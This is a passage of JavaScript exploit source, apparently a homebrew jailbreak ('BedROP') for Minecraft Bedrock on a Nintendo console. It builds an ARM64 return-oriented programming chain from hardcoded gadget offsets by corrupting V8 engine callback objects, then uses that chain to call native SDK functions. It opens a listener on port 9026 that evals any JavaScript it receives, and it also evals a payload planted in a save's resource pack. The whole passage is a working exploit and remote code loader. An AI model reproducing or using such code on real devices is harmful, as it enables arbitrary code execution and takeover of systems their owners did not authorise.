        // 0x00000000000001d4 : ldp x20, x19, [sp, #0x10] ; ldp x29, x30, [sp], #0x20 ; ret
        // 0x0000000001c1d280 : ldr x2, [x19, #8] ; ldp x20, x19, [sp, #0x20] ; ldp x22, x21, [sp, #0x10] ; ldp x29, x30, [sp], #0x30 ; br x2
        const gadget11 = main_base + 0x00000000000001d4n;
        const gadget12 = main_base + 0x0000000001c1d280n;
        
        
        // sdk 0x000000000001027c : ldp x16, x17, [sp], #0x10 ; ret
        // 0x0000000001536980 : ldp x2, x3, [sp, #0x10] ; ldp x0, x1, [sp], #0x20 ; ldp x6, x7, [sp, #0x10] ; ldp x4, x5, [sp], #0x20 ; mov sp, x29 ; ldp x29, x30, [sp], #0x10 ; br x17
        const gadget12a = sdk_base + 0x000000000001027cn;
        const gadget12b = main_base + 0x0000000001536980n;
        
        // return value -
        // 0x00000000000012c0 : ldr x21, [sp, #0x10] ; ldp x29, x30, [sp], #0x30 ; ret
        // 0x0000000001227bcc : str x0, [x21] ; ldp x30, x21, [sp], #0x20 ; ret
        const gadget13 = main_base + 0x00000000000012c0n;
        const gadget14 = main_base + 0x0000000001227bccn;

        // register restore -
        // old 0x0000000000111924 : ldp x22, x21, [sp, #0xb0] ; ldp x24, x23, [sp, #0xa0] ; ldp x26, x25, [sp, #0x90] ; ldp x28, x27, [sp, #0x80] ; ldp x29, x30, [sp, #0x70] ; add sp, sp, #0xd0 ; ret
        // 0x0000000000110fb0 : ldp x20, x19, [sp, #0x100] ; ldp x22, x21, [sp, #0xf0] ; ldp x24, x23, [sp, #0xe0] ; ldp x26, x25, [sp, #0xd0] ; ldp x28, x27, [sp, #0xc0] ; ldp x29, x30, [sp, #0xb0] ; add sp, sp, #0x110 ; ret
        const gadget21 = main_base + 0x0000000000110fb0n;
        // sdk 0x0000000000218e70 : str x26, [x19] ; ldp x20, x19, [sp, #0x40] ; ldp x22, x21, [sp, #0x30] ; ldp x24, x23, [sp, #0x20] ; ldp x26, x25, [sp, #0x10] ; ldp x29, x30, [sp], #0x50 ; ret
        const gadgetSaveX26 = sdk_base + 0x0000000000218e70n;
        
        
        // sp restore
        // 0x000000000041c964 : ldp x0, x1, [sp] ; ldp x2, x3, [sp, #0x10] ; ldp x4, x5, [sp, #0x20] ; ldp x6, x7, [sp, #0x30] ; ldp x29, x30, [sp, #0x40] ; add sp, sp, #0x50 ; nop ; ret
        // 0x00000000001e7a9c : ldp x29, x30, [sp], #0x10 ; br x2
        // 0x00000000006424d0 : ldr x16, [x0, #0xf8] ; ldp x0, x1, [x0] ; mov sp, x16 ; ret
        const gadget15 = sdk_base + 0x000000000041c964n;
        const gadget16 = sdk_base + 0x00000000001e7a9cn;
        const gadget17 = sdk_base + 0x00000000006424d0n;
        // sdk 0x0000000000376840 : ldr x2, [sp, #8] ; mov x0, x20 ; mov x1, x19 ; ldp x20, x19, [sp, #0x20] ; ldp x29, x30, [sp, #0x10] ; add sp, sp, #0x30 ; br x2
        const gadgetDumpRestore = sdk_base + 0x0000000000376840n;

        
        // Overwrite chi to point to fake_chi
        const orig_chi_tagged = read64(fti_addr + 0x30n);
        // write64(fti_addr + 0x30n, fake_chi + 1n);
        
        // Create fake_chi
        const chi_map      = read64(chi_addr + 0x00n);
        const chi_callback = read64(chi_addr + 0x10n);
        const chi_data     = read64(chi_addr + 0x18n);
        write64(fake_chi + 0x00n, chi_map);
        write64(fake_chi + 0x08n, fake_fgn + 1n);
        write64(fake_chi + 0x10n, chi_callback);
        write64(fake_chi + 0x18n, chi_data);
        
        // Create fake_fgn
        const fgn_map = read64(fgn_addr + 0x00n);
        write64(fake_fgn + 0x00n, fgn_map);
        write64(fake_fgn + 0x08n, gadget1);
        // Do not make this async unless you know what you are doing
        function call_rop(address, arg1 = 0x0n, arg2 = 0x0n, arg3 = 0x0n, arg4 = 0x0n, arg5 = 0x0n, arg6 = 0x0n) {
            const x21_leak = fake_chi_full + 0x1n;
            const pivot_vtable = fake_chi_full + 0x600n;
            const restore_context = fake_chi_full + 0xB00n;
            write64(fti_addr + 0x30n, fake_chi + 1n);

            function dispatch_callback(target, x0 = 0n, x2 = 0n) {
                write64(x21_leak + 0xF20n, target);
                write64(x21_leak + 0x12A8n, x0);
                write64(x21_leak + 0xF28n, x2);
            }

            function pivot_to(stack_addr) {
                const pivot_object = stack_addr - 0x10n;
                write64(pivot_vtable + 0x70n, gadget7);
                write64(pivot_object, pivot_vtable);
                write64(pivot_object + 0x08n, gadget8);
                dispatch_callback(gadget6, pivot_object);
            }

            // remember the | 1 for the fake_chi_full offsets to account for the tagged pointer
            // -- x19 leak -------------------------------------------------
            // gadget4: str x19, [x21, #0x68] ; ... ; blr x8
            dispatch_callback(gadget4, fake_chi_full + 0x100n);
            write64(fake_chi_full + 0x100n, fake_chi_full + 0x120n);
            write64(fake_chi_full + 0x138n, rop_epilogue);
            func.callable.apply(func, zeroArray)
            const x19_leak = read64(x21_leak + 0x68n);

            // -- x20 leak -------------------------------------------------
            // gadget5: str x20, [x21, #0x50] ; ... ; blr x8
            dispatch_callback(gadget5, fake_chi_full + 0x100n);
            write64(fake_chi_full + 0x100n, fake_chi_full + 0x120n);
            write64(fake_chi_full + 0x138n, rop_epilogue);
            func.callable.apply(func, zeroArray)
            const x20_leak = read64(x21_leak + 0x50n);

            const x22_leak = gadget1;                                    // loaded by initial gadget1

            // -- sp leak --------------------------------------------------
            // gadget2: ldp x0, x8, [x21, #0x68] ; mov x1, sp ; blr x8
            // gadget3: str x1, [x21, #0x20] ; ldr x8, [x0] ; ldr x8, [x8, #0x18] ; blr x8
            dispatch_callback(gadget2);
            write64(x21_leak + 0x68n, fake_chi_full + 0x100n);
            write64(x21_leak + 0x70n, gadget3);
            write64(fake_chi_full + 0x100n, fake_chi_full + 0x120n);
            write64(fake_chi_full + 0x138n, rop_epilogue);
            func.callable.apply(func, zeroArray)
            const sp_leak = read64(x21_leak + 0x20n);
            const x29_leak = sp_leak + 0x200n;

            // -- x23-x28 leak (via dump chain) ---------------------------
            const dump_chain_area = rop_chain_addr + 0x3000n;

            pivot_to(dump_chain_area);
            write64(restore_context, fake_chi_full + 0xC00n);
            write64(restore_context + 0x08n, 0n);
            write64(restore_context + 0xF8n, sp_leak);

            // Dump chain on fake stack (sp = dump_chain_area)
            // --- gadget10: enter the gadget sequence ---
            write64(dump_chain_area + 0x00n, dump_chain_area + 0x40n);    // x29 (ignored)
            write64(dump_chain_area + 0x08n, gadget10);                   // x30
            write64(dump_chain_area + 0x10n, 0n);                         // x0
            write64(dump_chain_area + 0x18n, 0n);                         // x1
            write64(dump_chain_area + 0x20n, 0n);                         // x2
            write64(dump_chain_area + 0x28n, 0n);                         // x3
            write64(dump_chain_area + 0x30n, 0n);                         // x4
            write64(dump_chain_area + 0x38n, 0n);                         // x5

            // --- gadget11 frame ---
            write64(dump_chain_area + 0x40n, 0n);                         // x29
            write64(dump_chain_area + 0x48n, gadget11);                   // x30

            // --- gadget12 frame: loads x20, x19, x22, x21 ---
            write64(dump_chain_area + 0x50n, 0n);                         // x29
            write64(dump_chain_area + 0x58n, gadget12);                   // x30
            write64(dump_chain_area + 0x60n, 0n);                         // x20
            write64(dump_chain_area + 0x68n, fake_chi_full + 0x600n);     // x19 -> trampoline pointer

            // gadget12 advances SP to 0xA0 and branches to gadget12a.
            write64(dump_chain_area + 0x70n, dump_chain_area + 0xF0n);    // x29 -> gadget12b's frame
            write64(dump_chain_area + 0x78n, gadget12b);                  // x30
            write64(dump_chain_area + 0x80n, x22_leak);                   // x22
            write64(dump_chain_area + 0x88n, 0n);                         // x21
            write64(dump_chain_area + 0x90n, restore_context);            // x20 -> restore-context address
            write64(dump_chain_area + 0x98n, 0n);                         // x19

            // gadget12a: pop the call target into x17.
            write64(dump_chain_area + 0xA0n, 0n);                         // x16
            write64(dump_chain_area + 0xA8n, gadget19);                   // x17

            // gadget12b: restore arguments without clobbering x2, then call x17.
            write64(dump_chain_area + 0xB0n, fake_chi_full + 0x700n);     // x0
            write64(dump_chain_area + 0xB8n, 0n);                         // x1
            write64(dump_chain_area + 0xC0n, 0n);                         // x2
            write64(dump_chain_area + 0xC8n, 0n);                         // x3
            write64(dump_chain_area + 0xD0n, 0n);                         // x4
            write64(dump_chain_area + 0xD8n, 0n);                         // x5
            write64(dump_chain_area + 0xE0n, 0n);                         // x6
            write64(dump_chain_area + 0xE8n, 0n);                         // x7
            write64(dump_chain_area + 0xF0n, x29_leak);                   // x29
            write64(dump_chain_area + 0xF8n, gadget13);                   // x30

            // gadget19 saves registers over 0xA0-0xFF. gadget20 skips to 0x3D0.
            write64(dump_chain_area + 0x3D0n, 0n);                        // x29
            write64(dump_chain_area + 0x3D8n, gadget13);                  // x30

            // --- gadget13: load x21 ---
            write64(dump_chain_area + 0x3E0n, 0n);                        // x29
            write64(dump_chain_area + 0x3E8n, gadget14);                  // x30
            write64(dump_chain_area + 0x3F0n, fake_rop_return_full);      // x21 -> store return value here
            write64(dump_chain_area + 0x3F8n, 0n);
            write64(dump_chain_area + 0x400n, 0n);
            write64(dump_chain_area + 0x408n, 0n);

            // --- gadget14 -> dump restore continuation ---
            write64(dump_chain_area + 0x410n, gadgetDumpRestore);         // x30
            write64(dump_chain_area + 0x418n, x21_leak);                  // x21
            write64(dump_chain_area + 0x430n, 0n);                        // unused
            write64(dump_chain_area + 0x438n, gadget17);                  // x2
            write64(dump_chain_area + 0x440n, x29_leak);                  // x29
            write64(dump_chain_area + 0x448n, rop_epilogue);              // x30
            write64(dump_chain_area + 0x450n, x20_leak);                  // x20
            write64(dump_chain_area + 0x458n, x19_leak);                  // x19

            // gadget12 -> gadget12a -> gadget12b -> gadget19
            write64(fake_chi_full + 0x608n, gadget12a);
            write64(fake_chi_full + 0x700n, fake_chi_full + 0x700n);      // gadget19's fake object
            write64(fake_chi_full + 0x700n + 0x98n, gadget20);

            func.callable.apply(func, zeroArray)

            // gadget19 saved x23-x28 at these offsets.
            const x23_leak = read64(dump_chain_area + 0xD8n);
            const x24_leak = read64(dump_chain_area + 0xD0n);
            const x25_leak = read64(dump_chain_area + 0xC8n);
            const x26_leak = read64(dump_chain_area + 0xC0n);
            const x27_leak = read64(dump_chain_area + 0xB8n);
            const x28_leak = read64(dump_chain_area + 0xB0n);
            const x26_restore = x26_leak & ~1n;

            // ACTUAL FUNCTION CALL with full register restore
            
            pivot_to(rop_chain_addr);

            // gadget12 dispatches through the stack trampoline.
            write64(fake_chi_full + 0x608n, gadget12a);

            // --- ROP chain on fake stack (sp = rop_chain_addr) ---
            // gadget10: load x0-x5 (arguments)
            write64(rop_chain_addr + 0x00n, rop_chain_addr + 0x40n);     // x29 (ignored)
            write64(rop_chain_addr + 0x08n, gadget10);                    // x30
            write64(rop_chain_addr + 0x10n, arg1);                        // x0
            write64(rop_chain_addr + 0x18n, arg2);                        // x1
            write64(rop_chain_addr + 0x20n, arg3);                        // x2
            write64(rop_chain_addr + 0x28n, arg4);                        // x3
            write64(rop_chain_addr + 0x30n, arg5);                        // x4
            write64(rop_chain_addr + 0x38n, arg6);                        // x5

            // gadget11: ldp x20,x19 ; ret to gadget12
            write64(rop_chain_addr + 0x40n, 0n);                          // x29
            write64(rop_chain_addr + 0x48n, gadget11);                    // x30

            // gadget12: load the trampoline pointer, then advance to its stack frame.
            write64(rop_chain_addr + 0x50n, 0n);                          // x29
            write64(rop_chain_addr + 0x58n, gadget12);                    // x30
            write64(rop_chain_addr + 0x60n, 0n);                          // x20
            write64(rop_chain_addr + 0x68n, fake_chi_full + 0x600n);      // x19 -> trampoline pointer

            // gadget12 advances SP to 0xA0 and branches to gadget12a.
            write64(rop_chain_addr + 0x70n, rop_chain_addr + 0xF0n);      // x29 -> gadget12b's frame
            write64(rop_chain_addr + 0x78n, gadget12b);                    // x30
            write64(rop_chain_addr + 0x80n, x22_leak);                    // x22
            write64(rop_chain_addr + 0x88n, 0n);                          // x21
            write64(rop_chain_addr + 0x90n, x20_leak);                    // x20
            write64(rop_chain_addr + 0x98n, 0n);                          // x19

            // gadget12a: pop the call target into x17.
            write64(rop_chain_addr + 0xA0n, 0n);                          // x16
            write64(rop_chain_addr + 0xA8n, address);                     // x17

            // gadget12b: restore all six arguments and branch through x17.
            write64(rop_chain_addr + 0xB0n, arg1);                        // x0
            write64(rop_chain_addr + 0xB8n, arg2);                        // x1
            write64(rop_chain_addr + 0xC0n, arg3);                        // x2
            write64(rop_chain_addr + 0xC8n, arg4);                        // x3
            write64(rop_chain_addr + 0xD0n, arg5);                        // x4
            write64(rop_chain_addr + 0xD8n, arg6);                        // x5
            write64(rop_chain_addr + 0xE0n, 0n);                          // x6
            write64(rop_chain_addr + 0xE8n, 0n);                          // x7
            write64(rop_chain_addr + 0xF0n, x29_leak);                    // x29
            write64(rop_chain_addr + 0xF8n, gadget13);                    // x30

            // gadget13: ldr x21, [sp, #0x10]; ldp x29,x30, [sp], #0x30; ret
            write64(rop_chain_addr + 0x100n, x29_leak);                   // x29
            write64(rop_chain_addr + 0x108n, gadget14);                   // x30
            write64(rop_chain_addr + 0x110n, fake_rop_return_full);       // x21 -> address to store return value
            write64(rop_chain_addr + 0x118n, 0n);
            write64(rop_chain_addr + 0x120n, 0n);
            write64(rop_chain_addr + 0x128n, 0n);

            // gadget14: str x0, [x21] ; ldp x30, x21, [sp], #0x20 ; ret
            write64(rop_chain_addr + 0x130n, gadget21);                   // x30 -> full register restore
            write64(rop_chain_addr + 0x138n, x21_leak);                   // x21

            // gadget21 restores x19-x30 and advances SP from 0x150 to 0x260.
            // Clear only x26's low tag bit: V8 uses x26 as an untagged roots base.
            write64(rop_chain_addr + 0x200n, x29_leak);                  // x29
            write64(rop_chain_addr + 0x208n, gadgetSaveX26);             // x30
            write64(rop_chain_addr + 0x210n, x28_leak);                  // x28
            write64(rop_chain_addr + 0x218n, x27_leak);                  // x27
            write64(rop_chain_addr + 0x220n, x26_restore);               // x26
            write64(rop_chain_addr + 0x228n, x25_leak);                  // x25
            write64(rop_chain_addr + 0x230n, x24_leak);                  // x24
            write64(rop_chain_addr + 0x238n, x23_leak);                  // x23
            write64(rop_chain_addr + 0x240n, x22_leak);                  // x22
            write64(rop_chain_addr + 0x248n, x21_leak);                  // x21
            write64(rop_chain_addr + 0x250n, x20_leak);                  // x20
            write64(rop_chain_addr + 0x258n, sp_leak + 0x140n);          // x19 -> saved x26 slot

            // gadgetSaveX26 writes the untagged root into the API-callback caller's
            // saved-x26 slot before its epilogue reloads it. CallApiCallback nests a
            // 0xc0 frame below the caller, and the caller saves x26 at [sp+0x80]:
            //   saved_x26 = (sp_leak + 0xc0) + 0x80 = sp_leak + 0x140.
            // (sp_leak+0x20 is a FunctionCallbackInfo local, NOT a saved register.)
            write64(rop_chain_addr + 0x260n, x29_leak);                  // x29
            write64(rop_chain_addr + 0x268n, gadget15);                  // x30
            write64(rop_chain_addr + 0x270n, x26_restore);               // x26
            write64(rop_chain_addr + 0x278n, x25_leak);                  // x25
            write64(rop_chain_addr + 0x280n, x24_leak);                  // x24
            write64(rop_chain_addr + 0x288n, x23_leak);                  // x23
            write64(rop_chain_addr + 0x290n, x22_leak);                  // x22
            write64(rop_chain_addr + 0x298n, x21_leak);                  // x21
            write64(rop_chain_addr + 0x2A0n, x20_leak);                  // x20
            write64(rop_chain_addr + 0x2A8n, x19_leak);                  // x19

            // gadgetSaveX26 advances SP to 0x2B0 and returns to gadget15.
            // gadget15 loads the restore context into x0, the SP-restorer into x2,
            // and gadget16 into x30.
            write64(rop_chain_addr + 0x2B0n, restore_context);            // x0
            write64(rop_chain_addr + 0x2B8n, 0n);                         // x1
            write64(rop_chain_addr + 0x2C0n, gadget17);                   // x2
            write64(rop_chain_addr + 0x2C8n, 0n);                         // x3
            write64(rop_chain_addr + 0x2D0n, 0n);                         // x4
            write64(rop_chain_addr + 0x2D8n, 0n);                         // x5
            write64(rop_chain_addr + 0x2E0n, 0n);                         // x6
            write64(rop_chain_addr + 0x2E8n, 0n);                         // x7
            write64(rop_chain_addr + 0x2F0n, 0n);                         // temporary x29
            write64(rop_chain_addr + 0x2F8n, gadget16);                   // x30

            // gadget16 reloads x29/x30 and branches to the SP-restorer in x2.
            write64(rop_chain_addr + 0x300n, x29_leak);                   // x29
            write64(rop_chain_addr + 0x308n, rop_epilogue);               // x30

            func.callable.apply(func, zeroArray);
            write64(fti_addr + 0x30n, orig_chi_tagged);

            return read64(fake_rop_return_full);
        }

        await log("ROP setup finished");            

        function malloc(size) {
            return call_rop(F_calloc, 1n, BigInt(size));
        }

        function free(addr) {
            return call_rop(F_free, addr);
        }

        function alloc_string(str) {
            const bytes = text_encode(str);
            const addr = malloc(bytes.length + 1);
            
            for (let i = 0; i < bytes.length; i++) {
                write8(addr + BigInt(i), bytes[i]);
            }
            
            write8(addr + BigInt(bytes.length), 0);
            
            return addr;
        }


        function show_dialog(string1, string2) {
            
            const ShowApplicationError_addr = sdk_base + 0x368f10n;
            
            const errarg_buffer = malloc(0x1014);        
            write8(errarg_buffer + 0x0n, 2n);
            write32(errarg_buffer + 0x8n, 1234n);
            write_string(errarg_buffer + 0xcn, "en-US");
            write_string(errarg_buffer + 0x14n, string1);
            write_string(errarg_buffer + 0x814n, string2);
            
            const ret = call_rop(ShowApplicationError_addr, errarg_buffer);
            free(errarg_buffer);
            return ret;
        }

        // ==== remote JS loader ====
        const PORT = 9026;

        const MAXSIZE = 500 * 1024;

        const F_Socket     = sdk_base + 0x159980n;  // nn::socket::Socket(int, int, int)
        const F_Bind       = sdk_base + 0x159870n;  // nn::socket::Bind(int, const sockaddr*, uint)
        const F_Listen     = sdk_base + 0x159900n;  // nn::socket::Listen(int, int)
        const F_Accept     = sdk_base + 0x159850n;  // nn::socket::Accept(int, sockaddr*, uint*)
        const F_Connect    = sdk_base + 0x159890n;  // nn::socket::Connect(int, const sockaddr*, uint)
        const F_GetSockName = sdk_base + 0x1598d0n; // nn::socket::GetSockName(int, sockaddr*, uint*)
        const F_SetSockOpt = sdk_base + 0x159920n;  // nn::socket::SetSockOpt(int, int, int, const void*, uint)
        const F_Recv       = sdk_base + 0x1597d0n;  // nn::socket::Recv(int, void*, size_t, int)
        const F_Send       = sdk_base + 0x159810n;  // nn::socket::Send(int, const void*, size_t, int)
        const F_SockClose  = sdk_base + 0x1599d0n;  // nn::socket::Close(int)
        const F_delete     = sdk_base + 0x094c00n;
        const F_commitSaveData = sdk_base + 0xab580n;

        const AF_INET = 2;
        const SOCK_STREAM = 1;
        const SOCK_DGRAM = 2;
        const SOL_SOCKET = 0xffff;
        const SO_REUSEADDR = 4;

        function socket(domain, type, protocol) {
            return BigInt.asIntN(32, call_rop(F_Socket, BigInt(domain), BigInt(type), BigInt(protocol)));
        }

        function bind(fd, addr, addrlen) {
            return BigInt.asIntN(32, call_rop(F_Bind, fd, addr, BigInt(addrlen)));
        }

        function listen(fd, backlog) {
            return BigInt.asIntN(32, call_rop(F_Listen, fd, BigInt(backlog)));
        }

        function accept(fd, addr, addrlen) {
            return BigInt.asIntN(32, call_rop(F_Accept, fd, addr, addrlen));
        }

        function connect(fd, addr, addrlen) {
            return BigInt.asIntN(32, call_rop(F_Connect, fd, addr, BigInt(addrlen)));
        }

        function getsockname(fd, addr, addrlen) {
            return BigInt.asIntN(32, call_rop(F_GetSockName, fd, addr, addrlen));
        }

        function setsockopt(fd, level, optname, optval, optlen) {
            return BigInt.asIntN(32, call_rop(F_SetSockOpt, fd, BigInt(level), BigInt(optname), optval, BigInt(optlen)));
        }

        function recv(fd, buf, len, flags) {
            return BigInt.asIntN(32, call_rop(F_Recv, fd, buf, BigInt(len), BigInt(flags)));
        }

        function send(fd, buf, len, flags) {
            return BigInt.asIntN(32, call_rop(F_Send, fd, buf, BigInt(len), BigInt(flags)));
        }

        function close(fd) {
            return BigInt.asIntN(32, call_rop(F_SockClose, fd));
        }
        function delete_file(path) {
            const buf = alloc_string(path);
            const ret = BigInt.asIntN(32, call_rop(F_delete, buf));
            free(buf);
            return ret;
        }
        function commitSaveData(mount) {
            const mount_addr = alloc_string(mount);
            const ret = call_rop(F_commitSaveData, mount_addr);
            free(mount_addr);
            return ret;
        }

        const sockaddr_in = malloc(16);
        const addrlen = malloc(8);
        const enable = malloc(4);
        const payload_buf = malloc(MAXSIZE);
        const line_buf = malloc(2048);

        let _log_socket_fd = null;
        const _loader_old_log = window.log;
        window.log = async function (message) {
            if (_log_socket_fd !== null) {
                try {
                    const line = String(message) + "\n";
                    write_string(line_buf, line);
                    send(_log_socket_fd, line_buf, text_encode(line).length, 0);
                } catch (e) {}
            }
            return _loader_old_log(message);
        };

        function create_socket() {
            for (let i = 0; i < 16; i++) write8(sockaddr_in + BigInt(i), 0);

            const sock_fd = socket(AF_INET, SOCK_STREAM, 0);
            if (sock_fd === -1n) {
                throw new Error("Socket creation failed: " + toHex(sock_fd));
            }

            write32(enable, 1);
            setsockopt(sock_fd, SOL_SOCKET, SO_REUSEADDR, enable, 4);

            write8(sockaddr_in, 16n);
            write8(sockaddr_in + 1n, 2n);
            write16(sockaddr_in + 2n, BigInt(((PORT & 0xff) << 8) | (PORT >> 8)));
            write32(sockaddr_in + 4n, 0n);

            const bind_ret = bind(sock_fd, sockaddr_in, 16);
            if (bind_ret === -1n) {
                close(sock_fd);
                throw new Error("Bind failed: " + toHex(bind_ret));
            }

            const listen_ret = listen(sock_fd, 3);
            if (listen_ret === -1n) {
                close(sock_fd);
                throw new Error("Listen failed: " + toHex(listen_ret));
            }

            return sock_fd;
        }

        function get_current_ip() {
            const fd = socket(AF_INET, SOCK_DGRAM, 0);
            if (fd === -1n) return null;

            write8(sockaddr_in, 16n);
            write8(sockaddr_in + 1n, 2n);
            write16(sockaddr_in + 2n, 0x5000n);
            write32(sockaddr_in + 4n, 0x08080808n);
            write32(sockaddr_in + 8n, 0n);
            write32(sockaddr_in + 12n, 0n);

            const connect_ret = connect(fd, sockaddr_in, 16);
            if (connect_ret === -1n) {
                close(fd);
                return null;
            }

            write32(addrlen, 16);
            const name_ret = getsockname(fd, sockaddr_in, addrlen);
            close(fd);
            if (name_ret === -1n) return null;

            const a = Number(read8(sockaddr_in + 4n));
            const b = Number(read8(sockaddr_in + 5n));
            const c = Number(read8(sockaddr_in + 6n));
            const d = Number(read8(sockaddr_in + 7n));
            if (a === 0 && b === 0 && c === 0 && d === 0) return null;

            return a + "." + b + "." + c + "." + d;
        }

        async function remote_js_loader() {
            try { Network.resetNetworkCommunication(); } catch (e) {}

            let setupFails = 0;

            while (true) {
                let current_ip = get_current_ip();
                let announced = false;
                while (current_ip === null) {
                    if (!announced) {
                        await log("network down - waiting for network..");
                        announced = true;
                    }
                    await sleep(2000);
                    current_ip = get_current_ip();
                }
                await log("current IP: " + current_ip);

                let sock_fd;
                try {
                    sock_fd = create_socket();
                    setupFails = 0;
                } catch (err) {
                    setupFails++;
                    if (setupFails % 3 === 0) {
                        try { Network.resetNetworkCommunication(); } catch (e) {}
                    }
                    await log("listener setup failed: " + err.message);
                    await sleep(2000);
                    continue;
                }

                const network_str = current_ip + ":" + PORT;

                let acceptFails = 0;
                let badConns = 0;
                while (true) {
                    try {
                        await log("Awaiting payload at " + network_str);

                        write32(addrlen, 16);
                        const client_fd = accept(sock_fd, sockaddr_in, addrlen);

                        if (client_fd === -1n) {
                            acceptFails++;
                            if (acceptFails >= 2) break;
                            continue;
                        }
                        acceptFails = 0;

                        let total_read = 0;
                        let read_error = false;

                        while (total_read < MAXSIZE) {
                            const bytes_read = recv(
                                client_fd,
                                payload_buf + BigInt(total_read),
                                MAXSIZE - total_read,
                                0
                            );

                            const n = Number(bytes_read);

                            if (n === 0) break;
                            if (n < 0) {
                                await log("read() error: " + n);
                                read_error = true;
                                break;
                            }

                            total_read += n;
                        }

                        if (read_error || total_read === 0) {
                            await log(read_error ? "connection dropped" : "No valid data received");
                            close(client_fd);
                            badConns++;
                            if (badConns >= 3) break;
                            continue;
                        }
                        badConns = 0;

                        const bytes = new Array(total_read);
                        for (let i = 0; i < total_read; i++) {
                            bytes[i] = Number(read8(payload_buf + BigInt(i)));
                        }

                        const js_code = bytes_to_string(bytes);

                        write32(enable, 1);
                        setsockopt(client_fd, SOL_SOCKET, 0x800, enable, 4);
                        _log_socket_fd = client_fd;

                        delete_file("user0:/minecraftpe/resource_init_lock")
                        commitSaveData("user0");
                        await log("Executing payload...");
                        try {
                            try {
                                await eval(js_code);
                                await log("Executed successfully");
                            } catch (e) {
                                await log("Error in payload: " + e.message);
                                await log(e.stack);
                            }
                        } finally {
                            _log_socket_fd = null;
                            close(client_fd);
                        }

                    } catch (e) {
                        await log("ERROR in accept loop: " + e.message);
                        await log(e.stack);
                    }
                }

                close(sock_fd);
                await log("listener dead - rebuilding on port " + PORT);
            }
        }
        await log("BedROP 1.1 by teseting. Thanks to Gezine for the original exploit and safenut for the custom panorama & in game UI");
        await log("Remote JS Loader starting...");
        // ==== save-first gate (ADDITIVE - the listener above is untouched) ====
        // On-device mode: read part 1 (core.js) and the persist marker from the
        // kaihen subpack on the save, validate part 1 (exact byte size + chain
        // marker), then direct-eval it - no network. Every missing / corrupt /
        // invalid / throwing path falls through to the untouched
        // remote_js_loader() listener, exactly as before. The listener function
        // itself is NOT edited.
        const SAVE_FIRST_CORE_PATH = "user0:/games/com.mojang/resource_packs/payload/subpacks/kaihen/hbui/core.js";
        const SAVE_FIRST_MARKER_PATH = "user0:/games/com.mojang/resource_packs/payload/subpacks/kaihen/hbui/persist.json";
        const SAVE_FIRST_EXPECTED_BYTES = 305637;  // exact dist/core-chain.js size at build time
        const SAVE_FIRST_MARKER = "__KAIHEN_CHAIN_PART1__";  // chain build marker (verified present at build time)

        const F_fopen  = sdk_base + 0x56de90n;   // FILE*  fopen(const char *path, const char *mode)
        const F_fread  = sdk_base + 0x5970e0n;   // size_t fread(void *ptr, size_t size, size_t nmemb, FILE *stream)
        const F_fclose = sdk_base + 0x595b00n;   // int    fclose(FILE *stream)

        function saveFirstFopenRo(filePath) {
            const a = alloc_string(filePath);
            const b = alloc_string("rb");
            const r = call_rop(F_fopen, a, b);
            free(a);
            free(b);
            return r;
        }

        // fread-until-EOF (same pattern as the live-verified save-read bench).
        // Returns a plain Array of byte values, or null if fopen failed.
        function saveFirstReadBytes(filePath, maxBytes) {
            const fh = saveFirstFopenRo(filePath);
            if (!fh) {
                return null;
            }
            const buf = malloc(maxBytes);
            if (!buf) {
                call_rop(F_fclose, fh);
                return null;
            }
            let total = 0;
            const CHUNK = 0x1000;
            while (total < maxBytes) {
                const chunk = Math.min(CHUNK, maxBytes - total);
                const n = call_rop(F_fread, buf + BigInt(total), 1n, BigInt(chunk), fh);
                const nn = Number(BigInt.asUintN(64, n));   // interpret as unsigned size_t
                if (nn === 0 || nn > chunk) {
                    break;                                  // EOF, or anomalous return
                }
                total += nn;
                if (nn < chunk) {
                    break;                                  // partial read = EOF
                }
            }
            const bytes = new Array(total);
            for (let i = 0; i < total; i++) {
                bytes[i] = Number(read8(buf + BigInt(i)));
            }
            call_rop(F_fclose, fh);
            free(buf);
            return bytes;
        }

        // Best-effort marker line: informational only, never a failure condition.
        try {
            const markerBytes = saveFirstReadBytes(SAVE_FIRST_MARKER_PATH, 0x1000);
            if (markerBytes) {
                const info = JSON.parse(bytes_to_string(markerBytes));
                const part1Sha = String(info.part1.sha256).slice(0, 12);
                await log("persist: MCSwitchFS-kaiHEN v" + info.payloadVersion + " - part1 " + part1Sha + "... (" + info.part1.bytes + " B)");
            }
        } catch (error) {
            // marker missing or unreadable: the gate below decides on its own
        }

        try {
            // +1 byte so an oversized file is detectable (total === expected+1 -> reject)
            const core = saveFirstReadBytes(SAVE_FIRST_CORE_PATH, SAVE_FIRST_EXPECTED_BYTES + 1);
            if (core && core.length === SAVE_FIRST_EXPECTED_BYTES) {
                const source = bytes_to_string(core);
                if (source.includes(SAVE_FIRST_MARKER)) {
                    await log("save-first: core.js validated (" + core.length + " B) - on-device mode");
                    await eval(source);   // direct eval: same scope the :9026 listener uses
                    await log("save-first: core.js executed");
                    // on-device mode: listener intentionally NOT started (network-free)
                } else {
                    await log("save-first: core.js marker missing (wrong build?) - listener mode");
                    remote_js_loader();
                }
            } else {
                await log("save-first: no valid core.js" + (core ? " (" + core.length + " B)" : " (missing)") + " - listener mode");
                remote_js_loader();
            }
        } catch (error) {
            await log("save-first: gate error (" + error.message + ") - listener mode");
            remote_js_loader();
        }
        // ==== end save-first gate ====

        
    } catch (e) {                
        await log('EXCEPTION: ' + e.message);
        await log(e.stack);
    }
    
})();